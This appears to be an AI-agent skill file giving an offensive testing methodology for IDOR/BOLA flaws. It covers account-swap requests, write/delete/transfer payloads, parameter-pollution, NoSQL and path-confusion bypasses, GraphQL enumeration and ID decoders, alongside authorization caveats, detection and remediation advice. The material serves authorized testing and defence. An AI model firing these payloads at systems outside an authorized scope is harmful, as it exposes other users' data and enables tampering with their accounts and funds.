---
name: godmode-idor
description: "IDOR / Broken Object Level Authorization (BOLA) for authorized web and API testing: finding and exploiting object references that the server fails to authorize. Covers object-reference discovery (path, query, body, header, GraphQL, nested IDs), enumeration of sequential IDs, UUID/hashid/base64 pitfalls, horizontal vs vertical escalation, blind/write/delete IDOR, HTTP method and parameter-pollution bypasses, mass-assignment overlap, and BOLA across REST/GraphQL APIs. Automation with Burp Autorize, AuthMatrix, Auth Analyzer, and InQL. Companion arsenal.md (enumeration + ID-format + bypass payloads) and bypasses.md. Load when testing any endpoint that takes an object identifier, when checking multi-tenant isolation, or triaging suspected IDOR/BOLA (OWASP API1:2023, A01)."
version: "1.2.0"
last_verified: "2026-12-31"
category: web
surface: "Web application / API"
severity: high
difficulty: intermediate
triggers:
  - "idor"
  - "insecure direct object reference"
  - "bola"
  - "broken object level authorization"
  - "object id enumeration"
  - "horizontal privilege escalation"
  - "autorize"
  - "multi-tenant isolation"
  - "cross-tenant"
  - "presigned url idor"
  - "uuid predictability"
  - "objectid"
tags:
  - idor
  - bola
  - access-control
  - api
  - owasp-top-10
mitre:
  - T1190
  - T1087
cwe:
  - CWE-639
  - CWE-284
  - CWE-862
  - CWE-863
  - CWE-566
  - CWE-340
owasp:
  - "A01:2021"
  - "A01:2025"
  - "API1:2023"
  - "WSTG-ATHZ-04"
capec:
  - CAPEC-180
tools:
  - burp-suite
  - autorize
  - authmatrix
  - auth-analyzer
  - inql
  - ffuf
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-access-control
  - godmode-sqli
  - godmode-prototype-pollution
  - godmode-api-security
authorization: required
sources:
  - title: "PortSwigger Web Security Academy — Insecure direct object references (IDOR)"
    url: "https://portswigger.net/web-security/access-control/idor"
    kind: docs
  - title: "OWASP API Security Top 10 — API1:2023 Broken Object Level Authorization"
    url: "https://owasp.org/API-Security/editions/2023/en/0xa1-broken-object-level-authorization/"
    kind: standard
  - title: "OWASP WSTG — Testing for IDOR (WSTG-ATHZ-04)"
    url: "https://owasp.org/www-project-web-security-testing-guide/stable/4-Web_Application_Security_Testing/05-Authorization_Testing/04-Testing_for_Insecure_Direct_Object_References"
    kind: standard
  - title: "OWASP WSTG — API Broken Object Level Authorization"
    url: "https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/12-API_Testing/02-API_Broken_Object_Level_Authorization"
    kind: standard
  - title: "Intigriti — IDOR: a complete guide to exploiting advanced IDOR vulnerabilities"
    url: "https://www.intigriti.com/researchers/blog/hacking-tools/idor-a-complete-guide-to-exploiting-advanced-idor-vulnerabilities"
    date: "2024"
    kind: writeup
  - title: "Snyk — BOLA: the API vulnerability hiding in plain sight"
    url: "https://snyk.io/articles/bola-the-api-vulnerability-hiding-in-plain-sight"
    kind: blog
  - title: "PortSwigger — Autorize (authorization testing extension)"
    url: "https://github.com/PortSwigger/autorize"
    kind: tool
  - title: "HackTricks — IDOR"
    url: "https://hacktricks.wiki/en/pentesting-web/idor.html"
    kind: research
  - title: "Kaur — Broken Object Level Authorization in the Wild: An Empirical Taxonomy from 100+ Bug Bounty Disclosures (arXiv:2605.25865)"
    url: "https://arxiv.org/abs/2605.25865"
    date: "2026-05-25"
    kind: research
  - title: "Escape (Tristan Kalos) — GraphQL IDOR vulnerabilities: what they are and how to fix"
    url: "https://escape.tech/blog/idor-in-graphql"
    date: "2023-09-14"
    kind: blog
  - title: "Huang et al. — Detecting Broken Object-Level Authorization Vulnerabilities in Database-Backed Applications (BolaRay, ACM CCS 2024)"
    url: "https://leehaofeng.github.io/papers/2024-BolaRay.pdf"
    date: "2024-10"
    kind: research
  - title: "RFC 9562 — Universally Unique IDentifiers (UUIDs), Security Considerations"
    url: "https://www.rfc-editor.org/rfc/rfc9562"
    date: "2024-05"
    kind: standard
  - title: "AppSec Labs (Nathan Touati) — Sandwich attacks on UUIDv1 reset tokens"
    url: "https://appsec-labs.com/sandwich-attacks/"
    date: "2024-12-18"
    kind: research
  - title: "ivision (QiTong Han) — Signed, Sealed, Delivered... Secure? Presigned URL IDOR"
    url: "https://research.ivision.com/signed-sealed-delivered-secure.html"
    date: "2024-11-22"
    kind: research
  - title: "CVE-2026-48616 — Rocket.Chat Livechat file download: rc_rid not bound to file, predictable ObjectId"
    url: "https://www.cve.org/CVERecord?id=CVE-2026-48616"
    date: "2026-06-16"
    kind: cve
  - title: "PayloadsAllTheThings — Insecure Direct Object References"
    url: "https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Insecure%20Direct%20Object%20References"
    kind: research
---

# IDOR / BOLA — Offensive Testing Methodology

An IDOR exists when the app uses a client-supplied reference to an object (a user ID, order number, document key, tenant ID) and fails to check that *this* caller is allowed to touch *that* object. Authentication is fine — authorization is missing. It is the single most common API flaw (OWASP API1:2023 / BOLA) precisely because it is invisible to pattern scanners: the request is well-formed and the account is legitimate; only the business relationship is wrong. Exploitation is conceptually simple (swap the ID) but finding every reference, defeating "unguessable" IDs, and distinguishing read from write/delete impact is where the work is.

> **Authorization:** You are accessing other principals' data by design — keep it strictly in scope, use accounts/objects the program provides, access the minimum needed to prove the finding, and never exfiltrate real third-party PII at scale. For bug bounty, re-read the program's data-handling rules. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Provision two low-priv accounts** (A and B) and, if testing vertical, one admin — note the object IDs each owns.
2. **Catalog every object reference** the client sends — path, query, body, headers, cookies, GraphQL args, nested JSON IDs.
3. **Swap A→B** on each reference and read the response: does A get B's object? That's horizontal IDOR.
4. **Escalate the verb** — IDOR on read is bad; on update/delete/transfer it's critical. Test each method.
5. **Defeat "unguessable" IDs** — leak them elsewhere (lists, exports, other endpoints), decode hashids/base64, or find predictable UUIDv1/ObjectId (conditions below).
6. **Test the checks beyond ownership** — membership, parent-child (hierarchy) and object status (draft/suspended/archived), and re-test after access is revoked or ownership transferred.
7. **Automate** with Autorize across the whole proxy history, then prove impact safely and write up.

---

## Reconnaissance & Surface Mapping — Find Every Reference

```text
# Object references hide in many places — enumerate all of them:
Path:     /api/users/1024/profile   /orders/58213   /files/9f3c/download
Query:    ?user_id=1024  ?account=58213  ?doc=9f3c  ?tenant=acme
Body:     {"userId":1024,"orderId":58213}   form fields   multipart
Headers:  X-User-Id, X-Account-Id, X-Tenant, Authorization-scoped IDs
Cookies:  uid=1024 (sometimes trusted for object scoping)
GraphQL:  query{ order(id:"58213"){...} }   node(id:"base64...")
Nested:   {"items":[{"productId":...,"ownerId":1024}]}   (deep IDs are often unchecked)
Indirect: filenames, S3 keys, export job IDs, invite tokens, websocket messages
```

Proxy both accounts through Burp and diff their traffic to learn the ID space (sequential? UUID? hashid? composite `tenant:object`?). Reference maps that look "random" are often base64/hex of a small integer — always decode.

---

## Detection & Triage

### The two-account swap (the reliable test)

```text
As account A, capture:  GET /api/orders/1001   -> 200, A's order
Replace 1001 with B's ID 1002, keep A's session:
  ├─ 200 + B's data            → IDOR confirmed (horizontal) — check the returned object's own id
  │                               equals B's id; some APIs ignore the param and return A's object
  ├─ 200 + empty/filtered      → scoped correctly, or filtered post-fetch (probe write/other fields)
  ├─ 403 / 404                 → access control present (try bypasses below before giving up)
  └─ 302 to login              → session issue, re-auth and retry
```

### Autorize (automate across the whole session)

```text
# Burp Autorize: add account B's (low-priv) Cookie/Authorization as a low-priv user (recent versions
#   take several low-priv users at once) and enable the unauthenticated check; set enforcement
#   detectors (string/regex/length) before trusting the verdicts.
# Browse the app as account A (high-priv). Autorize replays every request with B's token and
# classifies each: "Bypassed!" (B got A's resource) / "Enforced!" / "Is enforced??? (please configure)".
# Review every "Bypassed!" and manually confirm — this surfaces IDOR across hundreds of endpoints fast.
```

Autorize/Auth Analyzer give coverage; manual confirmation gives truth (filtered responses and multi-step flows fool the classifier). AuthMatrix is better for matrixing many roles × many endpoints.

---

## Exploitation

### Horizontal IDOR (same privilege, other tenant/user)

```http
GET /api/v2/users/1002/messages HTTP/1.1      # A's session, B's user id
Cookie: session=<A>
```

Increment/decrement numeric IDs; swap one account's GUID for another's; change a `tenant`/`org` parameter to a neighbour. Prove with a single, non-sensitive field of B's object (e.g. B's own username/order-date), not a bulk dump.

### Vertical IDOR (reach higher-privilege objects/functions)

```http
GET /api/admin/users/1024 HTTP/1.1            # low-priv session hitting an admin-scoped object
POST /api/users/1024/role {"role":"admin"}    # self-escalation via an under-authorized write
```

Overlaps with `godmode-access-control` (forced browsing, missing function-level auth) — IDOR is the object-level slice.

### Membership, hierarchy and state checks (beyond ownership)

BolaRay (ACM CCS 2024; 178 new bugs, 52 CVEs) found apps that check ownership but skip three other object-level checks:

```http
# Hierarchy: keep a parent you own, swap only the child (and the reverse)
DELETE /projects/{MY_PROJECT}/folders/{B_FOLDER}
# Membership / create-into: write into a container you are not a member of
POST /forums/{B_FORUM}/posts            POST /orgs/{B_ORG}/members
# Status: act on an object whose state should block it (draft, suspended, closed, archived)
POST /auctions/{SUSPENDED_ID}/buy-now   # WeBid CVE-2024-32166
```

Also re-test after state changes: remove B from the team, transfer ownership, downgrade a role, deactivate the account, let a share link expire — then replay B's old requests.

### Signed-URL and storage-layer references

The bug sits in the endpoint that *mints* the signed URL: a signature proves the URL was issued, not that the caller may read the object (ivision, 2024-11-22).

```http
POST /get-pre-signed-url {"key":"pdfs/124/receipt.pdf"}   # neighbour's key -> valid signed URL
GET  /s3-download.php?filePath=/                          # 302 to a signed bucket listing
GET  /GenPresignedURL?bucketName=                         # empty bucket -> list buckets, then empty objectKey
```

### Write / delete / transfer IDOR (critical impact)

```http
PUT  /api/orders/1002 {"shipping":"attacker addr"}   # modify another user's order
DELETE /api/files/9f3c                                # delete another tenant's file
POST /api/wallet/transfer {"from":1002,"to":1024,"amt":1}  # move someone else's funds (prove with $0.01/benign)
```

A read IDOR is a disclosure finding; a write/delete/transfer IDOR is integrity/critical — always test the mutating verbs, not just GET.

### Defeating "unguessable" references

```text
# UUIDs: not a control. RFC 9562 §8: implementations "SHOULD NOT assume that UUIDs are hard to guess"
#   and they "MUST NOT be used as security capabilities".
#   v1 (time + node + clock_seq): guessable only in a narrow window. Sandwich attack: generate your own
#   value, trigger the victim's, generate yours again; brute the timestamps between the two with the
#   known node/clock_seq (AppSec Labs, 2024-12-18). Practical online when the window is small.
#   v7: 48-bit ms timestamp leaks creation time, but 74 random bits -> leak it, don't brute it. v4: same.
#   Mongo ObjectId (4-byte ts | 5-byte per-process random | 3-byte counter): create probes to get fresh
#   anchors and fetch only ids in the counter gaps between them (Rocket.Chat CVE-2026-48616: Livechat
#   /file-upload/:fileId/:name never bound the file's room to rc_rid, and fileIds were predictable).
#   Harvest IDs from: list endpoints, search, exports, error messages, other users' public profiles,
#   referer leaks, old API versions, GraphQL node() enumeration.
# Hashids / base64 / hex: decode them — many "opaque" IDs are reversible encodings of a small int.
echo 'MTAwMg==' | base64 -d        # -> 1002
# Composite keys: tenant:object — change only the tenant half.
# Predictable derivations: md5(email), sequential-per-tenant, timestamp-based.
```

The right order: try to *leak* a valid target ID from a legitimate feature before brute-forcing — it's quieter and proves reachability.

### HTTP-method & parameter-pollution bypasses

```text
# Method swap when one verb is guarded and another isn't
GET blocked  -> try POST / PUT / PATCH / HEAD / OPTIONS on the same object
# Override headers some gateways honor
X-HTTP-Method-Override: GET      X-Original-URL: /api/orders/1002
# Parameter pollution / duplicate IDs — server uses a different copy than the authz check
?id=1001&id=1002      {"id":1001,"id":1002}      /orders/1001?id=1002
# Wrapping / type juggling the ID
{"id":[1002]}   {"id":"1002"}   {"id":{"$ne":1001}}   # last reaches NoSQL; see godmode-sqli
# Path/extension tricks
/api/orders/1002/      /api/orders/1002.json      /api/orders/1002%2f
```

### GraphQL BOLA

```graphql
# node() / global IDs often skip object-level checks
query { node(id: "T3JkZXI6MTAwMg==") { ... on Order { total shippingAddress } } }
# batched aliases to enumerate many objects in one request (watch rate limits & noise)
query { a:order(id:"1001"){total} b:order(id:"1002"){total} c:order(id:"1003"){total} }
```

Use InQL to pull the schema and list every query/mutation that takes an id, then replay each with B's token — InQL enumerates operations, it does not judge authorization. Some APIs use plain URI ids (`gid://gitlab/Project/123`): edit the trailing integer, no decoding needed. Batched aliasing is powerful but loud — cap it.

### Mass-assignment overlap

An IDOR on *which* object plus mass assignment on *which fields* is a common combo: `PUT /users/1002 {"id":1002,"isAdmin":true}` both targets another object and sets a field you shouldn't control. Test unexpected fields when a write IDOR is present (see `godmode-access-control`).

---

## Payload Arsenal

Curated high-signal set below; the **exhaustive** enumeration patterns, ID-format decoders, method/param/shape bypasses, and GraphQL BOLA payloads are in [`arsenal.md`](arsenal.md). Each is annotated with when/why it works. Authorized scope and provisioned accounts only.

### Reference locations to swap (fire the same swap at every one)

```text
Path segment:   /api/users/{ID}/...        /orders/{ID}        /files/{KEY}/download
Query:          ?user_id={ID}  ?account={ID}  ?doc={KEY}  ?tenant={SLUG}
Body (JSON):    {"userId":{ID}}   {"orderId":{ID}}   nested {"owner":{"id":{ID}}}
Headers:        X-User-Id / X-Account-Id / X-Tenant / X-Customer-Id: {ID}
Cookie:         uid={ID}; tenant={SLUG}   (sometimes trusted for scoping)
GraphQL:        node(id:"{B64}")   user(id:{ID})   relByIdConnection(id:"{ID}")
Filenames/keys: export job IDs, S3 keys, invite/reset tokens, WS message ids
```

### ID-format decoders (an "unguessable" ID is usually reversible)

```bash
echo 'MTAwMg==' | base64 -d                 # base64 -> 1002
echo 'T3JkZXI6MTAwMg==' | base64 -d          # GraphQL global id -> "Order:1002"
python3 -c "import hashids;print(hashids.Hashids().decode('gY'))"   # hashids -> int
# hex id 0x3ea = 1002 ; mongo ObjectId: first 8 hex = unix ts (predictable window)
# UUIDv1 = timestamp+node (sandwich-guessable in a narrow window) ; UUIDv4/v7 random bits (leak it instead)
```

### Shape / type / wrapping tricks (confuse the authz check, not the lookup)

```text
?id=1002         {"id":1002}         (baseline)
?id[]=1002       {"id":[1002]}        array-wrap: check keyed on scalar, lookup takes first
{"id":"1002"}    {"id":1002.0}        type juggle (string vs int vs float)
{"id":{"$ne":1001}}  {"id":{"id":1002}}  object-wrap -> NoSQL / nested bind (see godmode-sqli)
?id=1001&id=1002   id=1001%26id=1002   HPP: authz reads one copy, data layer the other
/orders/1001/../1002   /orders/1002%2f   /orders/1002.json   path-confusion variants
```

### GraphQL BOLA (object checks skip nested resolvers & aliases)

```graphql
query { node(id:"T3JkZXI6MTAwMg==") { ... on Order { total shippingAddress } } }  # global id, no per-field authz
query { a:order(id:1001){total} b:order(id:1002){total} c:order(id:1003){total} }  # aliased enumeration (cap it)
query { me { organization { members { id email } } } }                             # over-fetch via relation
```

---

## Bypass Playbook

When an object endpoint answers `403`/`404`/empty, do **not** conclude "secure" — run the tree below; the full set lives in [`bypasses.md`](bypasses.md). 404 is frequently the *authorized-denied* response in disguise.

```text
Guarded? vary ONE dimension at a time and watch for a 200 / different body:
  method    GET<->POST<->PUT<->PATCH<->DELETE<->HEAD ; + X-HTTP-Method-Override: GET
  location  move the id: path -> query -> body -> header -> cookie (authz keys off one)
  shape     id as array / object / string / float ; duplicate (HPP)
  version   /v1/ vs /v2/ vs /internal/ vs mobile host (old route lacks the check)
  content   Content-Type flip form<->json<->xml ; authz sometimes parses only one
  path      trailing / ; .json ; %2f ; /./ ; case ; ..;/ (proxy vs app normalization)
  leak-first  pull the valid target id from a list/export/search/GraphQL before brute force
```

---

## Current Techniques & Recent CVEs

IDOR/BOLA is overwhelmingly a per-app logic flaw (few library CVEs); the "current" column is methodology and recurring patterns. Verify any CVE before citing.

| Date | Technique / pattern | Applies to | Notes / Source |
|---|---|---|---|
| 2023 | **BOLA = #1 API risk** (API1:2023) — object-level checks missing on REST/GraphQL endpoints | APIs (REST/GraphQL) | OWASP API Security Top 10 2023 |
| 2026-05 | **Empirical BOLA taxonomy** — of 200 HackerOne IDOR/IAC-tagged reports (2021-2026), 107 classified, 84 (78.5%) confirmed BOLA; action-level (state-changing) BOLA was 41.7% of confirmed cases, vertical 11.9% — test write/transfer verbs, not just read | REST + GraphQL APIs | Kaur, arXiv:2605.25865 (single-author preprint) |
| 2024-10 | **Missing membership / hierarchy / status checks** — BolaRay: 178 new BOLA bugs, 52 CVEs, mostly checks other than ownership | database-backed web apps | Huang et al., ACM CCS 2024 |
| 2024-11 | **Presigned-URL minting IDOR** — foreign `key`, `/`, or empty `bucketName`/`objectKey` yields signed URLs to other users' objects or listings | S3-style storage fronted by an API | ivision (QiTong Han) |
| 2025 | **Tenant-scoped admin IDOR** — ZITADEL V2Beta org API let an admin of org A read/modify org B (CVE-2025-64431); Admin API let users without IAM roles change LDAP settings (CVE-2025-27507) | IdP / multi-tenant admin APIs | cvelistV5 records |
| 2024-03 | **Read key authorizes delete** — Grafana `DELETE /api/snapshots/<key>` with a view key from another org (CVE-2024-1313) | Grafana 9.5-10.x | cvelistV5 record |
| 2026-06 | **Predictable ObjectId + unbound container** — Rocket.Chat Livechat file download (CVE-2026-48616) | MongoDB-backed apps | cvelistV5 record |
| ongoing | **GraphQL ID enumeration** — base64 `Type:int` Relay ids and plain URI ids (`gid://gitlab/Project/123`) are editable; per-resolver authz often missing | GraphQL | see `godmode-graphql`; Escape (resolver-level authz) |
| 2024 | **Advanced IDOR bypasses** — method swap, param pollution, ID wrapping/encoding, blind IDOR via side effects | modern APIs behind gateways | Intigriti IDOR guide |
| ongoing | **UUID/hashid false confidence** — "unguessable" IDs leaked by list/export/GraphQL/webhook endpoints, or reversible encodings; UUIDv1 sandwich-guessable in a narrow window | apps relying on ID obscurity | RFC 9562 §8; AppSec Labs sandwich attacks (2024-12) |
| ongoing | **GraphQL node() + batched aliases** — enumerate objects bypassing per-field authz | GraphQL APIs | InQL methodology |
| ongoing | **Blind/write IDOR** — no data returned, but the mutation succeeds (email change, address, funds) | mutation endpoints | test PUT/DELETE/transfer, not just GET |

---

## WAF / Filter / Defense Bypass

```text
# When an object endpoint returns 403/404, before concluding it's safe:
- swap HTTP method (GET<->POST<->PUT<->PATCH), add X-HTTP-Method-Override
- duplicate/pollute the id param; send it in a second location (path vs body vs header)
- change content-type (form <-> json <-> xml) — authz sometimes keys off one parser
- add trailing slash / .json / %2f / case changes to the path
- try an older API version (/v1/ vs /v2/) that may lack the check
- supply the id as array/object to confuse type-based checks
```

404 can mean "not authorized" (deliberate) *or* "wrong shape" — vary the request before writing it off. See the full matrix (verb, id-location, HPP, type-juggle, path-normalization, version downgrade, content-type flip, leak-first) in [`bypasses.md`](bypasses.md).

---

## Proving Impact (Safe PoC)

- **Read IDOR:** retrieve one non-sensitive, clearly-not-yours field of the other account's object (e.g. B's order ID/date) using the program-provided B account. Screenshot both accounts' IDs to show the cross-access. Do not bulk-enumerate or pull real customers' PII.
- **Write/delete/transfer:** demonstrate on objects you control or that the program designates; use the smallest reversible change (transfer $0.01, change a benign field) and revert it. Never destroy real data to "prove" a delete — show a 200 on a test object.
- **Scale:** prove enumerability with 2–3 IDs, not thousands. State the theoretical scope in the report instead of harvesting it.
- Record the exact request pair (A vs B) so remediation is unambiguous.

## Detection / Defender View

- **In logs:** one session/account accessing many distinct object IDs in sequence (incrementing or scanning); a user ID appearing against objects owned by other users/tenants; spikes of 200s on object endpoints from a single principal; GraphQL batched-alias queries with many IDs; method-override headers.
- **Signatures/queries:** correlate `object_owner_id` vs `authenticated_user_id` at the data layer and alert on mismatches; rate/volume anomaly on per-object endpoints; detect sequential-ID walking; flag access to objects outside the caller's tenant.
- **Hunt:** accounts reading far more objects than peers; cross-tenant object access; export/list endpoints feeding later direct-object reads; 403/404 bursts (bypass probing) followed by a 200.

## Remediation

- **Enforce object-level authorization on every request**, server-side, checked against the authenticated principal — "does this user own/may-access this object?" — not just authentication.
- **Centralise the check** (policy/middleware) so every handler calls it; deny by default. Don't rely on the UI hiding IDs.
- **Scope queries to the owner**: `WHERE id = :id AND owner_id = :current_user` (or tenant) at the data layer, so an unowned ID returns nothing regardless of handler logic.
- **Use unpredictable references** (random UUIDv4) as *defense in depth* — never as the only control; obscurity is not authorization (RFC 9562 §8).
- **Check membership, parent-child binding and object status**, not just ownership; authorize at signed-URL minting time and reject empty/`/` keys.
- **Validate the full request**: reject duplicate/array IDs, enforce method on the route, apply the same authz across all API versions and content types.
- **Guard mutations and mass assignment**: allow-list writable fields; re-check ownership on update/delete/transfer; log and alert on cross-owner access.

## Engagement Cheatsheet

```bash
# 1. two accounts A,B; record each one's object IDs
# 2. map every reference (path/query/body/header/graphql/nested)
# 3. swap A->B on each; GET first, then PUT/DELETE/transfer
# 4. Autorize: low-priv token = B, browse as A, review every "Bypassed!"
# 5. unguessable id? decode (base64 -d / hashids) or leak from a list/export/graphql
# 6. bypass 403/404: method swap, param pollution, version downgrade, content-type flip
# 7. prove with ONE cross-account field (or $0.01 reversible write), screenshot, write up
```

## Pitfalls & OPSEC

- **Filtered responses fake safety** — a 200 with empty data may still leak via write side effects or a different field; probe mutations and error differences.
- **Autorize false positives/negatives** — multi-step flows, CSRF tokens, and post-fetch filtering fool it; confirm every hit manually.
- **404 ≠ secure** — it's often the authorized-denied response; vary method/shape/version before concluding.
- **Don't hoard data** — enumerating real users' PII is both noisy and an ethics/legal problem; prove with minimal samples and report scope.
- **Sequential scanning is loud** — anomaly detection flags one account walking IDs; throttle and keep samples small on production.
- **Shared/global objects** (public posts, shared docs) aren't IDOR — confirm the object is meant to be private before reporting.
- **Existence oracles** — 403 for real ids and 404 for fake ones lets you enumerate valid ids even when reads are blocked; log it as recon/low.
- **AuthMatrix is stale** (BApp last updated 2021); prefer Autorize multi-user or Auth Analyzer for many roles.
- **Session hygiene** — make sure you're truly using account A's session when swapping to B's ID; a stale cookie invalidates the test.

## Key References

- CWE-639 (Authorization Bypass Through User-Controlled Key), CWE-284, CWE-862, CWE-863, CWE-566, CWE-340; OWASP A01:2021, A01:2025, API1:2023 (BOLA); WSTG-ATHZ-04; CAPEC-180; ATT&CK T1190, T1087.
- PortSwigger Web Security Academy — IDOR / access control — https://portswigger.net/web-security/access-control/idor
- OWASP API Security Top 10 — API1:2023 BOLA — https://owasp.org/API-Security/editions/2023/en/0xa1-broken-object-level-authorization/
- OWASP WSTG — IDOR (ATHZ-04) and API BOLA — https://owasp.org/www-project-web-security-testing-guide/
- Intigriti — Advanced IDOR guide (2024) — https://www.intigriti.com/researchers/blog/hacking-tools/idor-a-complete-guide-to-exploiting-advanced-idor-vulnerabilities
- Snyk — BOLA hiding in plain sight — https://snyk.io/articles/bola-the-api-vulnerability-hiding-in-plain-sight
- Autorize — https://github.com/PortSwigger/autorize ; HackTricks — IDOR — https://hacktricks.wiki/en/pentesting-web/idor.html
- Kaur, "Broken Object Level Authorization in the Wild: An Empirical Taxonomy from 100+ Bug Bounty Disclosures" (arXiv:2605.25865, 2026-05-25) — https://arxiv.org/abs/2605.25865
- BolaRay (ACM CCS 2024) — https://leehaofeng.github.io/papers/2024-BolaRay.pdf ; Escape GraphQL IDOR — https://escape.tech/blog/idor-in-graphql
- RFC 9562 §8 — https://www.rfc-editor.org/rfc/rfc9562 ; AppSec Labs sandwich attacks — https://appsec-labs.com/sandwich-attacks/
- ivision presigned URLs — https://research.ivision.com/signed-sealed-delivered-secure.html ; Rocket.Chat CVE-2026-48616 — https://www.cve.org/CVERecord?id=CVE-2026-48616
